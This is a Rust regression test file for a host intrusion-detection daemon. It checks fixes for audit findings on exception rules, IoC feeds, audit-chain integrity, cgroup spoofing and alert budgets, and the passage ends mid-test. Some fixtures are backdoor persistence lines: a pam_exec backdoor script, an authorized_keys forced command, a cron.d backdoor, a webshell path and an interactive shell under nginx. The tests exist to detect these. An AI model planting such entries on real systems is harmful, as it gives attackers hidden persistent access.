//! Integration regression tests verifying remediation of the RASA security audit findings
//! (`WRD-01` through `WRD-30`).

#[path = "support/source_scan.rs"]
mod source_scan;

use std::path::Path;

#[test]
fn wrd01_current_user_ns_inum_follows_symlink_to_nsfs() {
    use std::os::linux::fs::MetadataExt;
    let got = warden::events::current_user_ns_inum();
    let stat_ino = std::fs::metadata("/proc/self/ns/user")
        .ok()
        .map(|m| m.st_ino())
        .filter(|&i| i != 0);
    assert_eq!(
        got, stat_ino,
        "WRD-01: must return nsfs stat inode, not lstat symlink inode"
    );
}

#[test]
fn wrd08_systemd_service_has_kernel_and_device_hardening() {
    let unit = std::fs::read_to_string("systemd/warden.service")
        .expect("systemd/warden.service must exist");
    assert!(
        unit.contains("ProtectKernelTunables=true"),
        "missing ProtectKernelTunables=true"
    );
    assert!(
        unit.contains("ProtectKernelModules=true"),
        "missing ProtectKernelModules=true"
    );
    assert!(
        unit.contains("PrivateDevices=true"),
        "missing PrivateDevices=true"
    );
}

#[test]
fn wrd09_phase6_validation_script_guards_work_dir_and_checks_uid_before_chmod() {
    let script = std::fs::read_to_string("scripts/phase6_privileged_validation.sh")
        .expect("phase6_privileged_validation.sh must exist");
    let sym_pos = script
        .find("[ -L \"$WORK\" ]")
        .expect("missing symlink check on WORK");
    let uid_pos = script
        .find("stat -c '%u' \"$WORK\"")
        .expect("missing uid check on WORK");
    let chmod_pos = script
        .find("chmod 0700 \"$WORK\"")
        .expect("missing 0700 permission lock on WORK");
    assert!(
        sym_pos < uid_pos && uid_pos < chmod_pos,
        "WRD-09: must check symlink and uid == 0 BEFORE chmod 0700"
    );
}

#[test]
fn wrd26_exception_engine_rejects_vacuous_wildcard_and_enforces_exe_boundary() {
    use warden::detect::{Finding, FindingType, ProcessInfo, Severity};
    use warden::enterprise_guard::{ExceptionEngine, ExceptionRule};

    let mut eng = ExceptionEngine::new();
    // Vacuous all-None rule must NEVER match.
    eng.add_rule(ExceptionRule {
        id: "vacuous".into(),
        exe_prefix: None,
        cgroup_contains: None,
        comm: None,
        reason: None,
        expires_epoch_secs: None,
    });
    // Prefix `/usr/bin/app` must NOT match `/usr/bin/app_evil`.
    eng.add_rule(ExceptionRule {
        id: "app-only".into(),
        exe_prefix: Some("/usr/bin/app".into()),
        cgroup_contains: None,
        comm: None,
        reason: None,
        expires_epoch_secs: None,
    });

    let evil = Finding {
        source_ts_ns: 1,
        event_type: FindingType::FileTamper,
        severity: Severity::High,
        summary: "test".into(),
        detail: serde_json::json!({"reason": "test"}),
        process: ProcessInfo {
            pid: 100,
            ppid: 1,
            uid: 1000,
            comm: "app_evil".into(),
            exe: Some("/usr/bin/app_evil".into()),
            cmdline: None,
            cgroup: None,
            starttime: None,
        },
        target_pid: None,
        wants_kill: false,
    };
    assert!(
        eng.match_exception(&evil, 100).is_none(),
        "WRD-26: vacuous rule and non-boundary exe_prefix must not suppress"
    );

    let legit = Finding {
        process: ProcessInfo {
            exe: Some("/usr/bin/app".into()),
            ..evil.process.clone()
        },
        ..evil
    };
    assert_eq!(
        eng.match_exception(&legit, 100).as_deref(),
        Some("app-only")
    );
}

#[test]
fn wrd27_ioc_engine_rejects_zero_prefix_cidrs_and_counts_accurately() {
    use warden::detect::Severity;
    use warden::ioc_engine::{IocEngine, IocMeta};

    let mut engine = IocEngine::new();
    let meta = IocMeta {
        feed: "test".into(),
        threat_actor: "apt".into(),
        mitre_technique: "T1071".into(),
        severity: Severity::Critical,
        source_path: None,
        feed_sha256: None,
        loaded_at_epoch: 0,
        expires_at_epoch: None,
    };
    assert!(
        !engine.add_cidr("0.0.0.0/0", meta.clone()),
        "WRD-27: 0.0.0.0/0 must be rejected"
    );
    assert!(
        !engine.add_cidr("::/0", meta.clone()),
        "WRD-27: ::/0 must be rejected"
    );
    assert!(engine.add_cidr("203.0.113.0/24", meta.clone()));
    assert!(engine.add_cidr("2001:db8::/32", meta));
    assert!(engine.match_ip("8.8.8.8").is_none());
    assert!(engine.match_ip("203.0.113.42").is_some());

    // Invalid SHA-256 must not increment loaded count.
    let loaded = engine.load_feed_lines(
        "f",
        "sha256,not_a_real_hash,apt,T1071\ncidr,0.0.0.0/0,apt,T1071\nip,198.51.100.7,apt,T1071\n",
    );
    assert_eq!(
        loaded, 1,
        "WRD-27: only valid accepted indicators must increment loaded"
    );
}

#[test]
fn wrd03_wrd04_wrd18_wrd20_bpf_object_rebuilt_and_present() {
    assert!(Path::new("bpf/warden.bpf.o").exists());
}

#[test]
fn wrd_02_main_wires_quarantine_set_static_keys() {
    let main_rs = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    let count = main_rs.matches("quarantine_ctrl.set_static_keys(").count();
    assert!(
        count >= 2,
        "WRD-02: src/daemon.rs must wire quarantine_ctrl.set_static_keys at startup and on SIGHUP reload (found {count})"
    );
}

#[test]
fn wrd_14_pam_and_authorized_keys_tag_only_reachable() {
    let pam = warden::blind_spots::inspect_persistence_content_safe(
        "/etc/pam.d/sshd",
        b"session optional pam_exec.so /tmp/backdoor.sh\n",
    );
    assert!(
        pam.is_some(),
        "WRD-14: /etc/pam.d/sshd pam_exec backdoor must be detectable"
    );

    let ssh = warden::blind_spots::inspect_persistence_content_safe(
        "/root/.ssh/authorized_keys",
        b"command=\"/tmp/implant.sh\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI...\n",
    );
    assert!(
        ssh.is_some(),
        "WRD-14: authorized_keys forced-command backdoor must be detectable"
    );

    // Private keys and /etc/shadow must still be refused. The PEM marker is
    // split with concat! so the sanitized release export does not mistake this
    // test fixture for leaked key material; the bytes are unchanged.
    assert!(warden::blind_spots::inspect_persistence_content_safe(
        "/root/.ssh/id_rsa",
        concat!("-----BEGIN OPENSSH ", "PRIVATE KEY-----\n").as_bytes()
    )
    .is_none());
    assert!(warden::blind_spots::inspect_persistence_content_safe(
        "/etc/shadow",
        b"root:$6$hash:19000:0:99999:7:::\n"
    )
    .is_none());
}

#[test]
fn wrd_25_audit_chain_binds_ppid_cgroup_starttime_wants_kill() {
    use warden::audit_chain::{canonical_detail_hash, verify_chain, AuditChain, VerifiableRecord};
    use warden::detect::{Finding, FindingType, ProcessInfo, Severity};

    let key = b"wrd-25-test-hmac-key";
    let mut chain = AuditChain::with_hmac_key(key.to_vec());
    let f = Finding {
        source_ts_ns: 42,
        event_type: FindingType::ProcessCreation,
        severity: Severity::Critical,
        summary: "test finding".to_string(),
        process: ProcessInfo {
            pid: 1001,
            ppid: 500,
            uid: 0,
            comm: "sh".to_string(),
            exe: Some("/bin/sh".to_string()),
            cmdline: Some("sh -c id".to_string()),
            cgroup: Some("/system.slice/app.service".to_string()),
            starttime: Some(987654),
        },
        target_pid: None,
        detail: serde_json::json!({"ok": true}),
        wants_kill: true,
    };
    let seal = chain.seal_finding(&f);
    assert!(seal.hmac_tag.is_some());

    let base = VerifiableRecord {
        seal,
        ts_ns: f.source_ts_ns,
        event_type: f.event_type.as_str().to_string(),
        severity: f.severity.as_str().to_string(),
        pid: f.process.pid,
        ppid: f.process.ppid,
        uid: f.process.uid,
        comm: f.process.comm.clone(),
        exe: f.process.exe.clone(),
        cmdline: f.process.cmdline.clone(),
        cgroup: f.process.cgroup.clone(),
        starttime: f.process.starttime,
        target_pid: f.target_pid,
        wants_kill: f.wants_kill,
        summary: f.summary.clone(),
        detail_hash: canonical_detail_hash(&f.detail),
    };
    assert!(verify_chain(std::slice::from_ref(&base), Some(key)).is_ok());

    let mut bad_ppid = base.clone();
    bad_ppid.ppid = 1;
    assert!(verify_chain(&[bad_ppid], Some(key)).is_err());

    let mut bad_cgroup = base.clone();
    bad_cgroup.cgroup = Some("/user.slice".to_string());
    assert!(verify_chain(&[bad_cgroup], Some(key)).is_err());

    let mut bad_start = base.clone();
    bad_start.starttime = Some(111111);
    assert!(verify_chain(&[bad_start], Some(key)).is_err());

    let mut bad_kill = base.clone();
    bad_kill.wants_kill = false;
    assert!(verify_chain(&[bad_kill], Some(key)).is_err());
}

#[test]
fn wrd_26_high_flood_cannot_starve_critical_alerts() {
    use warden::detect::{Finding, FindingType, ProcessInfo, Severity};
    use warden::enterprise_guard::{AlertBudgetController, BudgetDecision};

    let mut ctrl = AlertBudgetController::new(100, 3);
    let mk = |sev: Severity, pid: u32, ts: u64, reason: &str| Finding {
        source_ts_ns: ts,
        event_type: FindingType::ProcessCreation,
        severity: sev,
        summary: reason.to_string(),
        process: ProcessInfo {
            pid,
            ppid: 1,
            uid: 0,
            comm: "sh".to_string(),
            exe: Some("/bin/sh".to_string()),
            cmdline: None,
            cgroup: None,
            starttime: None,
        },
        target_pid: None,
        detail: serde_json::json!({"reason": reason}),
        wants_kill: false,
    };

    // Exhaust the global budget with High alerts.
    for i in 0..5u64 {
        let _ = ctrl.admit(&mk(
            Severity::High,
            100 + i as u32,
            1000 + i,
            &format!("high_{i}"),
        ));
    }

    // Critical must still be admitted (not starved by High flood).
    let decision = ctrl.admit(&mk(Severity::Critical, 999, 1010, "crit_rule"));
    assert!(
        matches!(decision, BudgetDecision::Emit { .. }),
        "WRD-26: Critical alerts must never be starved by High alert floods, got {decision:?}"
    );
}

#[test]
fn wrd_05_package_index_verify_does_not_downgrade_missing_digest_to_unverified() {
    use warden::binary_provenance::{PackageIndex, PackageIntegrityStatus};
    let mut idx = PackageIndex::new();
    idx.insert_package_file("/usr/bin/curl", "curl", Some("deadbeef"), None);
    let (pkg, status) = idx.verify("/usr/bin/curl", None, None);
    assert_eq!(pkg.as_deref(), Some("curl"));
    assert_eq!(
        status,
        PackageIntegrityStatus::Mismatch,
        "WRD-05: oversized/unhashed binary with expected digest must return Mismatch, not Unverified"
    );
}

#[test]
fn wrd_28_lineage_detects_pr_set_name_via_exe_basename() {
    use warden::detect::ProcessInfo;
    use warden::lineage::{classify_lineage_hops, AncestorHop};

    let ancestors = vec![AncestorHop {
        pid: 100,
        comm: "renamed_srv".to_string(),
        exe: Some("/usr/sbin/nginx".to_string()),
        synthetic: false,
    }];
    let child = ProcessInfo {
        pid: 200,
        ppid: 100,
        uid: 33,
        comm: "totally_benign".to_string(),
        exe: Some("/bin/bash".to_string()),
        cmdline: Some("bash -i".to_string()),
        cgroup: None,
        starttime: Some(20),
    };
    let alert = classify_lineage_hops(&child, &ancestors);
    assert!(
        alert.is_some(),
        "WRD-28: PR_SET_NAME comm spoofing must not bypass lineage classification when exe is known"
    );
}

#[test]
fn wrd_29_socket_fd_sharing_detects_unrelated_third_holder() {
    use std::collections::BTreeMap;
    use warden::socket_coverage::{
        classify_socket_fd_sharing, NamespaceTuple, SocketHolder, SocketSharingClass,
    };

    let ns = NamespaceTuple {
        pidns_ino: Some(1),
        netns_ino: Some(2),
        mntns_ino: Some(3),
        userns_ino: Some(4),
    };
    let mut holders_by_inode: BTreeMap<u64, Vec<SocketHolder>> = BTreeMap::new();
    holders_by_inode.insert(
        9999,
        vec![
            SocketHolder {
                pid: 10,
                ppid: Some(1),
                uid: Some(1000),
                comm: "parent".into(),
                exe: None,
                cgroup: None,
                starttime: Some(1),
                fd_count: 1,
                namespaces: ns.clone(),
            },
            SocketHolder {
                pid: 20,
                ppid: Some(10),
                uid: Some(1000),
                comm: "child".into(),
                exe: None,
                cgroup: None,
                starttime: Some(2),
                fd_count: 1,
                namespaces: ns.clone(),
            },
            SocketHolder {
                pid: 99,
                ppid: Some(50),
                uid: Some(1000),
                comm: "attacker".into(),
                exe: None,
                cgroup: None,
                starttime: Some(3),
                fd_count: 1,
                namespaces: ns,
            },
        ],
    );
    let res = classify_socket_fd_sharing(&holders_by_inode);
    assert_eq!(res.len(), 1);
    assert_eq!(
        res[0].sharing_class,
        SocketSharingClass::CrossLineageOrNamespaceTransfer,
        "WRD-29: an unrelated 3rd holder alongside a parent-child pair must be flagged as CrossLineageOrNamespaceTransfer"
    );
}

#[test]
fn wrd_30_dpi_rate_limit_enforced_when_ts_is_zero_and_procscan_cgroup_boundary() {
    use warden::config::Protect;
    use warden::dpi_meta::{BoundedWirePacket, DpiIngestionPipeline};
    use warden::procscan::ProcIdentity;

    let mut pipe = DpiIngestionPipeline::default();
    let mut dropped = 0usize;
    for i in 0..5000u32 {
        let ok = pipe.enqueue(BoundedWirePacket {
            ts_ns: 0,
            pid: 100,
            starttime: Some(1),
            service_key: "svc".to_string(),
            dest_port: Some(53),
            dest_ip: "1.1.1.1".to_string(),
            payload: vec![0x12, 0x34, (i & 0xff) as u8],
        });
        if !ok {
            dropped += 1;
        }
    }
    assert!(
        dropped > 0,
        "WRD-30: packets with ts_ns == 0 must not bypass DPI rate limiting"
    );

    let protect = Protect {
        cgroup_contains: vec!["sshd.service".to_string()],
        ..Protect::default()
    };
    let legit = ProcIdentity {
        cgroup: Some("/system.slice/sshd.service".to_string()),
        ..ProcIdentity::default()
    };
    let spoofed = ProcIdentity {
        cgroup: Some("/user.slice/fake-sshd.service-evil".to_string()),
        ..ProcIdentity::default()
    };
    assert!(protect.grants_immunity(&legit));
    assert!(
        !protect.grants_immunity(&spoofed),
        "WRD-30: cgroup_contains must enforce path-component boundaries"
    );
}

// ============================================================================
// RASA v6 Audit — Phase 1 Regression Tests (16 High-Impact Fixes)
// ============================================================================

fn mk_proc(pid: u32, ppid: u32, comm: &str, starttime: Option<u64>) -> warden::detect::ProcessInfo {
    warden::detect::ProcessInfo {
        pid,
        ppid,
        uid: 1000,
        comm: comm.to_string(),
        exe: None,
        cmdline: None,
        cgroup: None,
        starttime,
    }
}

fn mk_file_event(
    pid: u32,
    aux: u32,
    comm: &str,
    filename: &str,
    ts_ns: u64,
) -> warden::events::Event {
    warden::events::Event {
        kind: warden::events::Kind::File,
        actor_pid: pid,
        actor_ppid: 1,
        actor_uid: 1000,
        target_pid: 0,
        aux,
        ts_ns,
        comm: comm.to_string(),
        filename: filename.to_string(),
        file_inode: None,
        dest: None,
        protocol: None,
        connect_outcome: None,
        flow: None,
        creds: None,
        cred_state: None,
        cred_attempt: None,
        bpf_prog_type: None,
        actor_exe_file: None,
        access: None,
        signal_from_parent: false,
        signal_delivery: None,
        mount_info: None,
    }
}

#[test]
fn v6_defect_01_egress_decide_ignores_port_deny_hint_sentinel() {
    let bpf_src = include_str!("../bpf/warden.bpf.c");
    let fn_start = bpf_src
        .find("static __always_inline int egress_decide(")
        .expect("egress_decide must exist in bpf/warden.bpf.c");
    let fn_body = &bpf_src[fn_start..fn_start + 1600];
    assert!(
        fn_body.contains("WARDEN_EGRESS_HINT_PORT_DENY")
            || fn_body.contains("if (deny && *deny == 1)"),
        "DEFECT-01: egress_decide() must ignore WARDEN_EGRESS_HINT_PORT_DENY (deny == 2)"
    );
}

#[test]
fn v6_defect_02_drain_stale_stash_maps_uses_exact_kernel_pod_sizes() {
    let src = include_str!("../src/loader.rs");
    let fn_start = src
        .find("fn drain_stale_stash_maps(")
        .expect("drain_stale_stash_maps must exist");
    let body = &src[fn_start..src.len().min(fn_start + 1200)];
    assert!(
        body.contains("[u8; 28]"),
        "connect_pending value size must be 28B"
    );
    assert!(
        body.contains("[u8; 8]"),
        "accept_pending value size must be 8B"
    );
    assert!(
        body.contains("[u8; 64]"),
        "cred_pending value size must be 64B"
    );
    assert!(
        !body.contains("[u8; 80]"),
        "DEFECT-02: must not use oversized [u8; 80] Pod for stash maps"
    );
}

#[test]
fn v6_defect_03_canonical_detail_hash_strips_flat_audit_fields() {
    let base = serde_json::json!({
        "reason": "test_event",
        "filename": "/etc/shadow"
    });
    let with_flat = serde_json::json!({
        "reason": "test_event",
        "filename": "/etc/shadow",
        "audit_seq": 42,
        "audit_prev_hash": "aaaa",
        "audit_record_hash": "bbbb",
        "audit_hmac_tag": "cccc"
    });
    assert_eq!(
        warden::audit_chain::canonical_detail_hash(&base),
        warden::audit_chain::canonical_detail_hash(&with_flat),
        "DEFECT-03: flat audit_* fields must be stripped before hashing detail"
    );
}

#[test]
fn v6_defect_04_unanchored_to_anchored_upgrade_preserves_child_ancestry() {
    use warden::process_identity::{LifecycleTransition, ProcessIdentityEngine};

    let mut eng = ProcessIdentityEngine::new();
    // 1. Child observed while parent 5000 is still Unanchored.
    let child = mk_proc(5001, 5000, "sh", Some(200));
    eng.upsert_process(&child, LifecycleTransition::Exec, None, 2000);
    // 2. Parent 5000 now gets observed with its real starttime (Unanchored -> Anchored).
    let parent = mk_proc(5000, 1, "nginx", Some(100));
    eng.upsert_process(&parent, LifecycleTransition::Exec, None, 3000);

    let (hops, pids) = eng.ancestry(&child);
    assert!(
        pids.contains(&5000) && hops.iter().any(|h| h.comm == "nginx"),
        "DEFECT-04: child ancestry must remain intact after parent Unanchored -> Anchored upgrade (hops={hops:?}, pids={pids:?})"
    );
}

#[test]
fn v6_defect_05_responder_live_protect_refuses_fresh_protected_pid() {
    use warden::config::{Mode, Protect};
    use warden::detect::{Finding, FindingType, Severity};
    use warden::procscan::Protected;
    use warden::respond::{Action, Responder};

    let mut child = std::process::Command::new("sleep")
        .arg("15")
        .spawn()
        .expect("spawn sleep");
    let pid = child.id();

    let live_cg = std::fs::read_to_string(format!("/proc/{pid}/cgroup"))
        .ok()
        .and_then(|s| {
            s.lines()
                .next()
                .and_then(|l| l.splitn(3, ':').nth(2))
                .map(str::to_string)
        });

    if let Some(cg) = live_cg {
        let trimmed = cg.trim().trim_matches('/');
        if !trimmed.is_empty() && !trimmed.starts_with("user.slice") {
            let protect_cfg = Protect {
                cgroup_contains: vec![trimmed.to_string()],
                ..Protect::default()
            };

            let responder = Responder::new(Mode::Enforce, false);
            let empty_cache = Protected::default();
            // The finding must describe the live process consistently: a
            // fabricated event timestamp of 1 makes the responder's
            // recycled-pid check fire (the process started after the event)
            // before the live protect check this test exercises, on hosts
            // whose cgroup path enters this branch.
            let live_start = warden::events::starttime_of(pid);
            let finding = Finding {
                source_ts_ns: 0,
                event_type: FindingType::FileTamper,
                severity: Severity::Critical,
                summary: "test".to_string(),
                detail: serde_json::json!({}),
                process: mk_proc(pid, 1, "sleep", live_start),
                target_pid: None,
                wants_kill: true,
            };
            let action = responder.act_with_protect(&finding, &empty_cache, Some(&protect_cfg));
            assert_eq!(
                action,
                Action::Refused,
                "DEFECT-05: Responder must refuse killing a live protected PID even when cached Protected is empty"
            );
        }
    }
    let _ = child.kill();
    let _ = child.wait();
}

#[test]
fn v6_01_and_02_active_authority_key_excludes_previous_key_and_tofu_revocation_binds_id() {
    use warden::stage3_hardening::FleetIdentityState;

    let mut st = FleetIdentityState {
        node_id: "node-1".to_string(),
        tenant_id: "t1".to_string(),
        scope_id: Some("s1".to_string()),
        active_key_id: "key-2".to_string(),
        active_pub_hex: "22".repeat(32),
        previous_key_id: Some("key-1".to_string()),
        previous_pub_hex: Some("11".repeat(32)),
        grace_until_unix: 9_999_999_999,
        revoked_key_ids: std::collections::BTreeSet::new(),
        revoked_pub_keys_hex: std::collections::BTreeSet::new(),
        node_revoked: false,
        enrolled_at_unix: 1_000,
    };
    // During grace period, trusted_public_keys returns both active and previous,
    // but active_authority_key() returns ONLY the active key (never previous_pub_hex).
    assert_eq!(st.trusted_public_keys(1_100).len(), 2);
    assert_eq!(st.active_authority_key(), Some("22".repeat(32)));
    // Once active_key_id is revoked, active_authority_key() returns None.
    st.revoked_key_ids.insert("key-2".to_string());
    assert_eq!(st.active_authority_key(), None);

    let cs_src = source_scan::module_source("src/cloud_sync.rs");
    assert!(
        cs_src.contains("active_authority_key()"),
        "WARDEN-V6-02: cloud_sync must verify rotation/revocation strictly against active_authority_key()"
    );
    assert!(
        cs_src.contains("active_key_id == \"initial\""),
        "WARDEN-V6-01: cloud_sync must bind TOFU \"initial\" active_key_id to rev.revoke_key_id on verified revocation"
    );
}

#[test]
fn v6_03_guard_ancestor_dir_no_rename_flag_defined_and_enforced() {
    let hdr = include_str!("../bpf/warden.h");
    let bpf = include_str!("../bpf/warden.bpf.c");
    assert!(
        hdr.contains("WARDEN_GUARD_DIR_NO_RENAME"),
        "WARDEN-V6-03: bpf/warden.h must define WARDEN_GUARD_DIR_NO_RENAME"
    );
    assert!(
        bpf.contains("WARDEN_GUARD_DIR_NO_RENAME"),
        "WARDEN-V6-03: bpf/warden.bpf.c must enforce WARDEN_GUARD_DIR_NO_RENAME on rename/unlink"
    );
}

#[test]
fn v6_04_cgroup_anti_spoofing_blocks_user_slice_delegation() {
    use warden::config::Protect;
    use warden::procscan::ProcIdentity;

    let mut protect = Protect::default();
    protect
        .cgroup_contains
        .push("postgresql.service".to_string());
    let legit = ProcIdentity {
        cgroup: Some("/system.slice/postgresql.service".to_string()),
        ..ProcIdentity::default()
    };
    let user_slice_spoof = ProcIdentity {
        cgroup: Some(
            "/user.slice/user-1000.slice/user@1000.service/postgresql.service".to_string(),
        ),
        ..ProcIdentity::default()
    };
    let substr_spoof = ProcIdentity {
        cgroup: Some("/system.slice/my-postgresql.service.evil".to_string()),
        ..ProcIdentity::default()
    };
    assert!(protect.grants_immunity(&legit));
    assert!(
        !protect.grants_immunity(&user_slice_spoof),
        "WARDEN-V6-04: /user.slice delegation must not spoof system service immunity"
    );
    assert!(
        !protect.grants_immunity(&substr_spoof),
        "WARDEN-V6-04: substring overlap must not grant immunity"
    );
}

#[test]
fn v6_05_binary_provenance_inspect_for_pid_opens_proc_exe() {
    use warden::binary_provenance::BinaryProvenanceEngine;

    let mut eng = BinaryProvenanceEngine::default();
    // Exercise the live `/proc/<pid>/exe` path with a small, purpose-built child
    // rather than the test binary itself. The test harness binary can exceed
    // `MAX_HASH_BYTES` (64 MiB) in debug builds, in which case the engine
    // *correctly* declines to hash it and `sha256` is `None` for reasons unrelated
    // to this regression. Binding the assertion to a small child keeps the test
    // focused on the `/proc/<pid>/exe` read path.
    let mut child = std::process::Command::new("sleep")
        .arg("30")
        .spawn()
        .expect("spawn sleep helper for /proc/<pid>/exe coverage");
    let pid = child.id();
    let live_exe = std::fs::read_link(format!("/proc/{pid}/exe"))
        .expect("readlink /proc/<pid>/exe")
        .to_string_lossy()
        .to_string();
    let rec = eng
        .inspect_binary_for_pid(pid, &live_exe)
        .expect("inspect_binary_for_pid must inspect live /proc/<pid>/exe");
    let _ = child.kill();
    let _ = child.wait();
    assert!(rec.is_elf);
    assert!(rec.sha256.is_some());
    assert!(eng
        .inspect_binary_for_pid(999_999_999, "/bin/sh (deleted)")
        .is_none());
}

#[test]
fn v6_06_normalize_proc_slashes_resolves_dots_and_removes_tmp_mount_ignores() {
    use warden::config::Config;
    use warden::detect::normalize_proc_slashes;

    assert_eq!(
        normalize_proc_slashes("/proc/./self/fd/5"),
        "/proc/self/fd/5"
    );
    assert_eq!(
        normalize_proc_slashes("/proc/1/../self/fd/5"),
        "/proc/self/fd/5"
    );
    assert_eq!(
        normalize_proc_slashes("/proc//thread-self/./root"),
        "/proc/thread-self/root"
    );
    let cfg = Config::safe_default();
    assert!(
        !cfg.mount_rules
            .ignore_source_prefixes
            .iter()
            .any(|p| p == "/tmp/newroot" || p == "/tmp/.private"),
        "WARDEN-V6-06: world-writable /tmp/newroot and /tmp/.private must not be in default ignore_source_prefixes"
    );
}

#[test]
fn v6_07_judge_file_host_wide_detectors_bypass_app_files_only() {
    use warden::config::{AppIdentity, Config, FileRules};
    use warden::detect::Detector;
    use warden::events::FileOp;

    let mut cfg = Config::safe_default();
    cfg.app = AppIdentity::default(); // empty cgroup_contains
    cfg.file_rules = FileRules::default(); // app_files_only == true
    let det = Detector::new(cfg);

    // Persistence rename-into-path must fire even with app_files_only = true and no app cgroup.
    let ev_persist = mk_file_event(
        999_999,
        FileOp::Rename as u32,
        "bash",
        "/etc/cron.d/backdoor",
        1_000_000,
    );
    assert!(
        det.judge(&ev_persist).is_some(),
        "WARDEN-V6-07: persistence rename-into-path must fire even when app_files_only is true"
    );

    // Webshell create must fire even with app_files_only = true and no app cgroup.
    let ev_web = mk_file_event(999_999, 0, "nginx", "/var/www/html/shell.php", 2_000_000);
    assert!(
        det.judge(&ev_web).is_some(),
        "WARDEN-V6-07: web-tier webshell detection must fire even when app_files_only is true"
    );
}

#[test]
fn v6_14_quarantine_set_static_keys_prunes_active_and_sync_ttl_lpm_aggregates() {
    use std::collections::BTreeMap;
    use warden::egress::{
        EgressKey, EgressLpmV4Map, EgressLpmV6Map, LpmRule, LpmV4KeySpec, LpmV6KeySpec,
    };
    use warden::quarantine::{QuarantineController, QuarantineMode};

    #[derive(Default)]
    struct MockLpmV4(BTreeMap<LpmV4KeySpec, LpmRule>);
    impl EgressLpmV4Map for MockLpmV4 {
        fn insert(&mut self, key: &LpmV4KeySpec, val: &LpmRule) -> anyhow::Result<()> {
            self.0.insert(*key, *val);
            Ok(())
        }
        fn remove(&mut self, key: &LpmV4KeySpec) -> anyhow::Result<()> {
            self.0.remove(key);
            Ok(())
        }
        fn entries(&self) -> anyhow::Result<BTreeMap<LpmV4KeySpec, LpmRule>> {
            Ok(self.0.clone())
        }
    }
    #[derive(Default)]
    struct MockLpmV6;
    impl EgressLpmV6Map for MockLpmV6 {
        fn insert(&mut self, _: &LpmV6KeySpec, _: &LpmRule) -> anyhow::Result<()> {
            Ok(())
        }
        fn remove(&mut self, _: &LpmV6KeySpec) -> anyhow::Result<()> {
            Ok(())
        }
        fn entries(&self) -> anyhow::Result<BTreeMap<LpmV6KeySpec, LpmRule>> {
            Ok(BTreeMap::new())
        }
    }

    #[derive(Default)]
    struct MockEgressMap(BTreeMap<EgressKey, warden::egress::EgressRule>);
    impl warden::egress::EgressPolicyMap for MockEgressMap {
        fn insert(&mut self, k: &EgressKey, v: &warden::egress::EgressRule) -> anyhow::Result<()> {
            self.0.insert(*k, *v);
            Ok(())
        }
        fn remove(&mut self, k: &EgressKey) -> anyhow::Result<()> {
            self.0.remove(k);
            Ok(())
        }
        fn entries(&self) -> anyhow::Result<BTreeMap<EgressKey, warden::egress::EgressRule>> {
            Ok(self.0.clone())
        }
    }
    let mut emap = MockEgressMap::default();
    let mut qc = QuarantineController::new(QuarantineMode::Armed);
    let p1 = warden::net_defense::ContainmentProposal {
        action: "egress_deny_dest",
        dest_ip: "198.51.100.42".to_string(),
        dest_port: Some(443),
        recommended_ttl_secs: 600,
        reason: "c2_1",
        safe_to_arm: true,
        safety_guard_note: None,
    };
    let p2 = warden::net_defense::ContainmentProposal {
        action: "egress_deny_dest",
        dest_ip: "198.51.100.42".to_string(),
        dest_port: Some(80),
        recommended_ttl_secs: 300,
        reason: "c2_2",
        safe_to_arm: true,
        safety_guard_note: None,
    };
    qc.evaluate_proposal(&p1, 1_000_000_000, Some(&mut emap));
    qc.evaluate_proposal(&p2, 1_000_000_000, Some(&mut emap));
    assert_eq!(qc.active_count(), 2);

    let mut m4 = MockLpmV4::default();
    let mut m6 = MockLpmV6;
    let synced = qc.sync_ttl_lpm(Some((&mut m4, &mut m6)));
    assert_eq!(synced, 1);
    let rule =
        m4.0.values()
            .next()
            .expect("aggregated LPM rule must exist");
    assert_eq!(
        rule.port, 0,
        "WARDEN-V6-14: overlapping ports on same IP must aggregate to port 0 (all ports)"
    );
    assert_eq!(
        rule.expires_ns,
        1_000_000_000 + 600 * 1_000_000_000,
        "WARDEN-V6-14: aggregated LPM rule must retain max expires_ns"
    );

    let mut addr = [0u8; 16];
    addr[..4].copy_from_slice(&[198, 51, 100, 42]);
    let static_k = EgressKey {
        family: libc::AF_INET as u32,
        protocol: libc::IPPROTO_TCP as u32,
        addr,
        port: 443u16.to_be(),
        _pad: 0,
    };
    qc.set_static_keys([static_k]);
    assert_eq!(
        qc.active_count(),
        1,
        "WARDEN-V6-14: set_static_keys must prune colliding entries from self.active"
    );
}

#[test]
fn v6_18_incident_correlator_caps_pid_maps_unconditionally() {
    use warden::detect::{Finding, FindingType, Severity};
    use warden::incident::IncidentCorrelator;

    let mut corr = IncidentCorrelator::new();
    let make = |i: u32| Finding {
        source_ts_ns: 1_000_000 + (i as u64) * 1000,
        event_type: FindingType::FileTamper,
        severity: Severity::High,
        summary: "test".to_string(),
        detail: serde_json::json!({"reason": "test"}),
        process: mk_proc(10_000 + i, 4242, "sh", Some(100 + i as u64)),
        target_pid: None,
        wants_kill: false,
    };
    for i in 0..3000u32 {
        let f = make(i);
        corr.correlate(&f, &[4242]);
    }
    // V6-18's contract is that the secondary PID indexes stay *bounded* under
    // sustained PID churn. It deliberately does not promise that a particular
    // early incident survives: once the index exceeds its cap, lineage keys are
    // trimmed (in `HashMap` order), so after enough churn the oldest incident may
    // legitimately be evicted. Assert the real invariant instead of hash order.
    let (incidents, pid_index, latest_pid) = corr.index_sizes();
    let max = warden::incident::MAX_ACTIVE_INCIDENTS;
    assert!(
        incidents <= max,
        "WARDEN-V6-18: active incidents must stay capped ({incidents} > {max})"
    );
    assert!(
        pid_index <= max * 4,
        "WARDEN-V6-18: pid_to_incident must stay capped ({pid_index} > {})",
        max * 4
    );
    assert!(
        latest_pid <= pid_index,
        "WARDEN-V6-18: latest_pid_key ({latest_pid}) must not exceed pid_to_incident ({pid_index})"
    );
    // The correlator must remain usable after churn.
    let tail = make(3000);
    let tail_link = corr.correlate(&tail, &[4242]);
    assert!(
        corr.get_incident(&tail_link.incident_id).is_some(),
        "WARDEN-V6-18: correlator must keep producing retrievable incidents"
    );
    let inc_src = include_str!("../src/incident.rs");
    assert!(
        inc_src.contains("self.prune_pid_maps();"),
        "WARDEN-V6-18: correlate() must call prune_pid_maps() unconditionally"
    );
}

#[test]
fn v6_19_taint_eviction_priority_protects_ptrace_and_inode_over_rwx() {
    use warden::taint::{TaintSource, TaintTracker, MAX_TAINTED_PIDS};

    assert!(
        TaintSource::InMemoryRwxStaging.eviction_priority()
            < TaintSource::SensitiveInodeAccess.eviction_priority()
    );
    assert!(
        TaintSource::SensitiveInodeAccess.eviction_priority()
            < TaintSource::PtraceInjection.eviction_priority()
    );

